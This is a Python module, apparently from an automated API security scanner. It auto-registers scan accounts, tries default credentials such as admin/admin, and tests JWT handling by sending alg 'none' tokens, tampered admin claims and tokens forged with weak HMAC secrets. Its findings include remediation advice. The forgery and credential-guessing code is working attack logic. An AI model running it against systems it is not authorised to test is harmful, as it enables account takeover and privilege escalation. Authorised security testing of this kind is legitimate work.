"""
API Autonomous Authentication Engine
Detects API registration and login endpoints, synthesizes JSON payloads,
registers autonomous scan accounts, acquires Bearer JWT tokens, and maintains sessions.
"""

import json
import time
import random
import logging
import urllib.request
import urllib.error
from typing import Dict, Any, Optional, Tuple, List
from urllib.parse import urljoin, urlparse

logger = logging.getLogger(__name__)

STANDARD_API_REGISTER_PATHS: List[str] = [
    "/rest/user/register",
    "/api/register",
    "/api/v1/register",
    "/api/v1/auth/register",
    "/api/signup",
    "/api/users",
    "/auth/register",
]
STANDARD_API_LOGIN_PATHS: List[str] = [
    "/rest/user/login",
    "/api/login",
    "/api/v1/auth/login",
    "/api/v1/login",
    "/api/auth/login",
    "/auth/login",
    "/api/user/login",
    "/api/users/login",
    "/api/authenticate",
    "/api/token",
    "/oauth/token",
]
COMMON_REGISTER_PATHS: List[str] = list(STANDARD_API_REGISTER_PATHS)
COMMON_LOGIN_PATHS: List[str] = list(STANDARD_API_LOGIN_PATHS)


class APIAuthEngine:
    """
    Autonomous handler for REST API registration, authentication, and JWT session maintenance.
    """

    def __init__(self, base_url: str):
        p = urlparse(base_url)
        self.base_url = f"{p.scheme}://{p.netloc}"
        self.session_token: Optional[str] = None
        self.auth_headers: Dict[str, str] = {}
        self.registered_account: Optional[Dict[str, str]] = None
        self.is_authenticated: bool = False
        self.last_login_transaction: Optional[Dict[str, Any]] = None

    def auto_discover_and_authenticate(
        self,
        discovered_endpoints: Optional[List[str]] = None,
        credentials: Optional[Any] = None,
        api_spec: Optional[Any] = None,
    ) -> Dict[str, Any]:
        """
        Main entry point: Attempts registration and login across candidate API endpoints.
        Supports direct api_spec ingestion when provided by the tester, avoiding fuzzing.
        Prioritizes user-supplied credentials when available.
        """
        # 1. Extract API auth routes from discovered endpoints or tester-provided spec
        discovered_routes = self._probe_api_docs(discovered_endpoints, api_spec=api_spec)
        candidate_registers = list(discovered_routes.get("register", []))
        candidate_logins = list(discovered_routes.get("login", []))

        if discovered_endpoints:
            for ep in discovered_endpoints:
                ep_low = ep.lower()
                if "register" in ep_low and ep not in candidate_registers:
                    candidate_registers.insert(0, ep)
                elif "login" in ep_low and ep not in candidate_logins:
                    candidate_logins.insert(0, ep)

        # If no registration or login routes were discovered from specs, use standard paths if credentials provided
        if not candidate_registers and not candidate_logins:
            if credentials:
                candidate_logins = list(STANDARD_API_LOGIN_PATHS)
            else:
                return {
                    "is_authenticated": False,
                    "auth_headers": self.auth_headers,
                    "registered_account": None,
                    "token": None,
                    "transaction": None,
                }

        # 2. Attempt autonomous registration
        rnd_id = random.randint(1000, 9999)
        test_user = f"scan_user_{rnd_id}"
        test_pass = f"PassW0rd_{rnd_id}!"
        test_email = f"{test_user}@scanner.local"

        reg_success, reg_endpoint = self._try_register(candidate_registers, test_user, test_pass, test_email)

        # 3. Attempt login with user credentials, registered account, or default credentials
        login_users = []

        # If user explicitly supplied credentials, prioritize them first
        if credentials:
            if isinstance(credentials, dict):
                u = credentials.get("user") or credentials.get("username")
                p = credentials.get("pass") or credentials.get("password")
                if u and p:
                    login_users.append((str(u).strip(), str(p).strip()))
            elif isinstance(credentials, str) and ":" in credentials:
                parts = credentials.split(":", 1)
                login_users.append((parts[0].strip(), parts[1].strip()))

        # Crucial: test BOTH test_email and test_user because modern REST APIs require email
        if reg_success:
            login_users.append((test_email, test_pass))
            login_users.append((test_user, test_pass))
        
        # Fallback candidates
        login_users.extend([
            ("admin", "admin"),
            ("admin", "password"),
            ("guest", "guest")
        ])

        for u, p in login_users:
            auth_token, login_ep = self._try_login(candidate_logins, u, p)
            if auth_token:
                self.session_token = auth_token
                self.auth_headers["Authorization"] = f"Bearer {auth_token}"
                token_cookie = f"token={auth_token}"
                if "Cookie" in self.auth_headers and self.auth_headers["Cookie"]:
                    self.auth_headers["Cookie"] = f"{self.auth_headers['Cookie'].rstrip(';')}; {token_cookie}"
                else:
                    self.auth_headers["Cookie"] = token_cookie
                self.is_authenticated = True
                self.registered_account = {
                    "username": u,
                    "password": p,
                    "token": auth_token,
                    "login_endpoint": login_ep
                }
                logger.info(f"[+] [API Auth Engine] Successfully authenticated as '{u}'! JWT: {auth_token[:25]}...")
                break

        return {
            "is_authenticated": self.is_authenticated,
            "auth_headers": self.auth_headers,
            "registered_account": self.registered_account,
            "token": self.session_token,
            "transaction": self.last_login_transaction,
        }

    def provision_account(
        self,
        username: Optional[str] = None,
        password: Optional[str] = None,
        email: Optional[str] = None,
        discovered_endpoints: Optional[List[str]] = None,
    ) -> Optional[Dict[str, Any]]:
        """
        Autonomously provision and authenticate a dedicated user account.
        Returns dict with username, password, token, and auth_headers if successful.
        """
        rnd_id = random.randint(10000, 99999)
        u = username or f"scan_user_{rnd_id}"
        p = password or f"ScanPass_{rnd_id}!"
        em = email or f"{u}@scanner.local"

        discovered_routes = self._probe_api_docs()
        candidate_registers = list(discovered_routes.get("register", [])) + [p for p in COMMON_REGISTER_PATHS if p not in discovered_routes.get("register", [])]
        candidate_logins = list(discovered_routes.get("login", [])) + [p for p in COMMON_LOGIN_PATHS if p not in discovered_routes.get("login", [])]

        if discovered_endpoints:
            for ep in discovered_endpoints:
                ep_low = ep.lower()
                if "register" in ep_low and ep not in candidate_registers:
                    candidate_registers.insert(0, ep)
                elif "login" in ep_low and ep not in candidate_logins:
                    candidate_logins.insert(0, ep)

        reg_success, _ = self._try_register(candidate_registers, u, p, em)
        login_users = [(em, p), (u, p)] if reg_success else []
        login_users.extend([("admin", "admin"), ("admin", "password"), ("guest", "guest")])

        for lu, lp in login_users:
            tok, lep = self._try_login(candidate_logins, lu, lp)
            if tok:
                return {
                    "username": lu,
                    "password": lp,
                    "token": tok,
                    "login_endpoint": lep,
                    "auth_headers": {"Authorization": f"Bearer {tok}"},
                }
        return None

    def provision_dual_accounts(
        self,
        discovered_endpoints: Optional[List[str]] = None,
    ) -> Tuple[Optional[Dict[str, Any]], Optional[Dict[str, Any]]]:
        """
        Autonomously provision two distinct tenant user accounts (User A and User B)
        for dual-role differential access control auditing.
        """
        rnd_a = random.randint(1000, 4999)
        rnd_b = random.randint(5000, 9999)
        user_a = self.provision_account(
            username=f"tenant_a_{rnd_a}",
            password=f"TenantA_Pass_{rnd_a}!",
            discovered_endpoints=discovered_endpoints,
        )
        user_b = self.provision_account(
            username=f"tenant_b_{rnd_b}",
            password=f"TenantB_Pass_{rnd_b}!",
            discovered_endpoints=discovered_endpoints,
        )
        return user_a, user_b

    def _probe_api_docs(
        self,
        discovered_endpoints: Optional[List[str]] = None,
        api_spec: Optional[Any] = None,
    ) -> Dict[str, List[str]]:
        """
        Dynamically ingests tester-supplied API specifications or discovers them across candidate endpoints,
        and semantically extracts authentication and registration routes based on HTTP methods,
        wire parameters, schema fields, and operation metadata.
        Target-agnostic and protocol-compliant. Avoids blind fuzzing when no spec or endpoints are provided.
        """
        routes: Dict[str, List[str]] = {"register": [], "login": []}

        try:
            from core.api_spec_discovery import APISpecDiscoveryEngine
            engine = APISpecDiscoveryEngine(self.base_url)
            discovered_ops, _ = engine.discover_and_parse(
                candidate_endpoints=discovered_endpoints,
                api_spec=api_spec,
                timeout=4.0,
                allow_wordlist_probing=True,
            )

            for op in discovered_ops:
                m_upper = op.get("method", "").upper()
                if m_upper not in ("POST", "PUT"):
                    continue

                path = op.get("path") or op.get("raw_path") or ""
                reason = op.get("reason", "").lower()
                op_text = f"{path} {reason}".lower()

                props = set(op.get("parameters", []))
                sample_body = op.get("sample_body", {})
                if isinstance(sample_body, dict):
                    props.update(sample_body.keys())

                props_lower = {str(k).lower() for k in props}
                has_auth_fields = ("password" in props_lower or "pass" in props_lower) and any(
                    f in props_lower for f in ("email", "username", "user", "login")
                )

                is_register = any(k in op_text for k in ("register", "signup", "create user", "sign up", "registration")) or \
                              (has_auth_fields and any(k in op_text for k in ("user", "account", "member")) and not any(k in op_text for k in ("login", "auth", "token")))
                is_login = any(k in op_text for k in ("login", "signin", "authenticate", "token", "sign in", "auth")) or \
                           (has_auth_fields and any(k in op_text for k in ("session", "token", "jwt", "oauth")))

                if is_register and path not in routes["register"]:
                    routes["register"].append(path)
                if is_login and path not in routes["login"]:
                    routes["login"].append(path)

        except Exception as e:
            logger.debug(f"[APIAuthEngine] Spec discovery notice: {e}")

        # Passive fallback: inspect any passed-in discovered endpoints for auth routes
        if discovered_endpoints:
            for ep in discovered_endpoints:
                ep_low = ep.lower()
                if any(k in ep_low for k in ("register", "signup", "sign-up")):
                    if ep not in routes["register"]:
                        routes["register"].append(ep)
                elif any(k in ep_low for k in ("login", "signin", "sign-in", "authenticate", "token")):
                    if ep not in routes["login"]:
                        routes["login"].append(ep)

        return routes

    def _try_register(self, candidate_paths: List[str], username: str, password: str, email: str) -> Tuple[bool, str]:
        """
        Try to register a new user on candidate registration paths.
        """
        payloads = [
            {"username": username, "password": password, "phone_number": "555-0199", "email": email},
            {"username": username, "password": password, "phone_number": "555-0199"},
            {"email": email, "password": password},
            {"username": username, "password": password, "email": email},
            {"username": username, "password": password},
            {"user": username, "pass": password, "email": email}
        ]

        for path in candidate_paths:
            target = urljoin(self.base_url, path)
            for body in payloads:
                try:
                    data = json.dumps(body).encode("utf-8")
                    req = urllib.request.Request(
                        target,
                        data=data,
                        headers={
                            "Content-Type": "application/json",
                            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
                        }
                    )
                    with urllib.request.urlopen(req, timeout=4) as resp:
                        ct = (resp.headers.get("Content-Type") or "").lower()
                        # Reject HTML responses from SPAs or generic catch-all routes
                        if "text/html" in ct or "text/plain" in ct:
                            continue
                        if not ("application/json" in ct or "application/problem+json" in ct):
                            continue
                        if resp.status in (200, 201):
                            resp_body = resp.read().decode("utf-8", errors="ignore")
                            try:
                                parsed = json.loads(resp_body)
                                if isinstance(parsed, (dict, list)):
                                    logger.info(f"[+] [API Auth] Successfully registered '{username}' at {target}")
                                    return True, target
                            except Exception:
                                continue
                except urllib.error.HTTPError as e:
                    # 400 with user already exists is also a valid route indicator
                    if e.code in (400, 409):
                        try:
                            ct = (e.headers.get("Content-Type") or "").lower()
                            if "text/html" not in ct:
                                err_body = e.read().decode("utf-8", errors="ignore").lower()
                                if "exists" in err_body or "registered" in err_body:
                                    return True, target
                        except Exception:
                            pass
                except Exception:
                    pass
        return False, ""

    def _try_login(self, candidate_paths: List[str], username: str, password: str) -> Tuple[Optional[str], str]:
        """
        Try to log in on candidate login paths and extract JWT tokens.
        """
        payloads = [
            {"email": username, "password": password},
            {"username": username, "password": password},
            {"user": username, "pass": password},
            {"login": username, "password": password}
        ]

        for path in candidate_paths:
            target = urljoin(self.base_url, path)
            for body in payloads:
                content_attempts = [
                    ("application/json", json.dumps(body).encode("utf-8")),
                    ("application/x-www-form-urlencoded", urllib.parse.urlencode(body).encode("utf-8")),
                ]
                for ct_type, data in content_attempts:
                    try:
                        req = urllib.request.Request(
                            target,
                            data=data,
                            headers={
                                "Content-Type": ct_type,
                                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                                "Accept": "application/json, */*",
                            }
                        )
                        with urllib.request.urlopen(req, timeout=4) as resp:
                            ct = (resp.headers.get("Content-Type") or "").lower()
                            # Strictly reject HTML responses (e.g. SPA index.html fallbacks)
                            if "text/html" in ct:
                                continue
                            if resp.status == 200:
                                resp_body = resp.read().decode("utf-8", errors="ignore")
                                try:
                                    res_json = json.loads(resp_body)
                                    if not isinstance(res_json, dict):
                                        continue
                                    tok_found = None
                                    # Extract token from common response keys
                                    for token_key in ("auth_token", "token", "access_token", "jwt", "id_token", "bearer"):
                                        if token_key in res_json and isinstance(res_json[token_key], str):
                                            tok_found = res_json[token_key]
                                            break
                                    if not tok_found and "authentication" in res_json and isinstance(res_json["authentication"], dict):
                                        auth_obj = res_json["authentication"]
                                        if "token" in auth_obj and isinstance(auth_obj["token"], str):
                                            tok_found = auth_obj["token"]
                                    if not tok_found and "data" in res_json and isinstance(res_json["data"], dict):
                                        data_obj = res_json["data"]
                                        for k in ("token", "token_string", "access_token"):
                                            if k in data_obj and isinstance(data_obj[k], str):
                                                tok_found = data_obj[k]
                                                break

                                    if tok_found:
                                        self.last_login_transaction = {
                                            "url": target,
                                            "method": "POST",
                                            "headers": {"content-type": ct_type},
                                            "response_headers": {str(k).lower(): str(v) for k, v in resp.headers.items()},
                                            "post_data": data.decode("utf-8", errors="ignore"),
                                            "status": 200,
                                            "response_body": resp_body[:2000],
                                            "latency_ms": 15,
                                            "source": "api_auth_engine",
                                        }
                                        return tok_found, target
                                except Exception:
                                    pass
                    except Exception:
                        pass
        return None, ""

    @classmethod
    def _b64_url_decode(cls, s: str) -> bytes:
        """Decode base64url string with dynamic padding."""
        s = s.replace("-", "+").replace("_", "/")
        padding = 4 - (len(s) % 4)
        if padding and padding != 4:
            s += "=" * padding
        import base64
        return base64.b64decode(s)

    @classmethod
    def _b64_url_encode(cls, data: bytes) -> str:
        """Encode bytes to base64url string without padding."""
        import base64
        return base64.b64encode(data).decode("utf-8").replace("+", "-").replace("/", "_").rstrip("=")

    @classmethod
    def audit_jwt_vulnerabilities(
        cls,
        token: str,
        test_endpoint: str,
        base_headers: Optional[Dict[str, str]] = None,
        timeout: int = 4,
        candidate_secrets: Optional[List[str]] = None,
    ) -> List[Dict[str, Any]]:
        """
        PortSwigger & OWASP API2 JWT Security Audit Module:
        1. Tests 'alg': 'none' signature bypass with stripped signature.
        2. Tests unverified signature privilege escalation by tampering claims.
        3. Tests HMAC-SHA256 token forgery using candidate/discovered secrets.
        """
        findings = []
        if not token or token.count(".") != 2:
            return findings

        parts = token.split(".")
        try:
            header = json.loads(cls._b64_url_decode(parts[0]).decode("utf-8", errors="ignore"))
            payload = json.loads(cls._b64_url_decode(parts[1]).decode("utf-8", errors="ignore"))
        except Exception:
            return findings

        req_headers = dict(base_headers or {})

        # -------------------------------------------------------------
        # 1. Algorithm "none" Bypass
        # -------------------------------------------------------------
        for none_alg in ("none", "None", "NONE"):
            tampered_header = dict(header)
            tampered_header["alg"] = none_alg
            t_head_b64 = cls._b64_url_encode(json.dumps(tampered_header).encode("utf-8"))
            t_body_b64 = parts[1]
            tampered_jwt = f"{t_head_b64}.{t_body_b64}."

            probe_headers = dict(req_headers)
            probe_headers["Authorization"] = f"Bearer {tampered_jwt}"
            probe_headers["User-Agent"] = "Mozilla/5.0"

            try:
                req = urllib.request.Request(test_endpoint, headers=probe_headers)
                with urllib.request.urlopen(req, timeout=timeout) as resp:
                    if resp.status == 200:
                        body_txt = resp.read().decode("utf-8", errors="ignore")
                        if not any(err in body_txt.lower() for err in ("invalid token", "unauthorized", "expired", "signature verification failed")):
                            findings.append({
                                "name": "JWT Authentication Bypass via 'alg': 'none'",
                                "vuln_type": "jwt_alg_none",
                                "severity": "CRITICAL",
                                "cvss_score": 9.8,
                                "cve_id": "CWE-347",
                                "method": "GET",
                                "matched_at": test_endpoint,
                                "matched_url": test_endpoint,
                                "target_url": test_endpoint,
                                "request_headers": probe_headers,
                                "poc_payload": tampered_jwt,
                                "response_snippet": body_txt[:400],
                                "description": (
                                    f"The application accepted an unsigned JWT with 'alg': '{none_alg}'. "
                                    "Attackers can craft arbitrary JWT tokens with forged claims without possessing the signing key."
                                ),
                                "impact": "Complete authentication bypass and arbitrary account takeover across the entire application.",
                                "remediation": "Reject all JWT tokens where the algorithm header is set to 'none'. Enforce strict cryptographic signature verification on all received tokens.",
                            })
                            break
            except Exception:
                pass

        # -------------------------------------------------------------
        # 2. Unverified Signature Privilege Escalation
        # -------------------------------------------------------------
        tampered_payload = dict(payload)
        elevated = False
        for k in ("admin", "isAdmin", "is_admin", "root"):
            if k in tampered_payload:
                tampered_payload[k] = True
                elevated = True
        for k in ("role", "roles", "group", "authority"):
            if k in tampered_payload:
                tampered_payload[k] = "admin" if isinstance(tampered_payload[k], str) else ["admin"]
                elevated = True
        if not elevated:
            tampered_payload["role"] = "admin"

        t_body_b64 = cls._b64_url_encode(json.dumps(tampered_payload).encode("utf-8"))
        tampered_jwt = f"{parts[0]}.{t_body_b64}.{parts[2]}"

        probe_headers = dict(req_headers)
        probe_headers["Authorization"] = f"Bearer {tampered_jwt}"
        probe_headers["User-Agent"] = "Mozilla/5.0"

        try:
            req = urllib.request.Request(test_endpoint, headers=probe_headers)
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                if resp.status == 200:
                    body_txt = resp.read().decode("utf-8", errors="ignore")
                    if not any(err in body_txt.lower() for err in ("invalid token", "unauthorized", "signature", "forbidden")):
                        findings.append({
                            "name": "JWT Privilege Escalation via Unverified Signature",
                            "vuln_type": "jwt_unverified_signature",
                            "severity": "CRITICAL",
                            "cvss_score": 9.1,
                            "cve_id": "CWE-347",
                            "method": "GET",
                            "matched_at": test_endpoint,
                            "matched_url": test_endpoint,
                            "target_url": test_endpoint,
                            "request_headers": probe_headers,
                            "poc_payload": tampered_jwt,
                            "response_snippet": body_txt[:400],
                            "description": (
                                "The application accepted a modified JWT payload with elevated administrative claims "
                                "without validating the token's cryptographic signature."
                            ),
                            "impact": "Vertical privilege escalation to administrator or arbitrary user impersonation.",
                            "remediation": "Always verify JWT signatures using a strong, tamper-proof secret or public key before trusting claims.",
                        })
        except Exception:
            pass

        # -------------------------------------------------------------
        # 3. Weak / Hardcoded Secret Key Forgery (HS256)
        # -------------------------------------------------------------
        import hmac
        import hashlib
        effective_secrets = list(candidate_secrets or [])
        default_dict = ["secret", "key", "jwt_secret", "secret_key", "password", "123456", "admin"]
        for ds in default_dict:
            if ds not in effective_secrets:
                effective_secrets.append(ds)

        for secret_cand in effective_secrets:
            if not secret_cand:
                continue
            forged_header = dict(header)
            forged_header["alg"] = "HS256"
            f_head_b64 = cls._b64_url_encode(json.dumps(forged_header).encode("utf-8"))
            forged_payload = dict(payload)
            forged_payload["sub"] = "admin"
            forged_payload["admin"] = True
            forged_payload["role"] = "admin"
            f_body_b64 = cls._b64_url_encode(json.dumps(forged_payload).encode("utf-8"))
            signing_input = f"{f_head_b64}.{f_body_b64}".encode("utf-8")
            sig = hmac.new(secret_cand.encode("utf-8"), signing_input, hashlib.sha256).digest()
            f_sig_b64 = cls._b64_url_encode(sig)
            forged_jwt = f"{f_head_b64}.{f_body_b64}.{f_sig_b64}"

            probe_headers = dict(req_headers)
            probe_headers["Authorization"] = f"Bearer {forged_jwt}"
            probe_headers["User-Agent"] = "Mozilla/5.0"

            try:
                req = urllib.request.Request(test_endpoint, headers=probe_headers)
                with urllib.request.urlopen(req, timeout=timeout) as resp:
                    if resp.status == 200:
                        body_txt = resp.read().decode("utf-8", errors="ignore")
                        if not any(err in body_txt.lower() for err in ("invalid token", "unauthorized", "signature", "forbidden")):
                            findings.append({
                                "name": f"Forged JWT Authentication Bypass via Hardcoded Secret Key ('{secret_cand}')",
                                "vuln_type": "jwt_secret_forgery",
                                "severity": "CRITICAL",
                                "cvss_score": 9.8,
                                "cve_id": "CWE-798",
                                "method": "GET",
                                "matched_at": test_endpoint,
                                "matched_url": test_endpoint,
                                "target_url": test_endpoint,
                                "request_headers": probe_headers,
                                "poc_payload": forged_jwt,
                                "response_snippet": body_txt[:400],
                                "description": (
                                    f"The application accepted an administrative JWT forged and signed using the discovered secret key '{secret_cand}'. "
                                    "Attackers can forge arbitrary tokens for any user or administrator, bypassing all authentication."
                                ),
                                "impact": "Complete authentication and authorization bypass. Full takeover of all user and administrative accounts.",
                                "remediation": "Revoke the exposed secret key immediately. Use high-entropy, cryptographically random keys stored securely in a vault.",
                            })
                            break
            except Exception:
                pass

        return findings

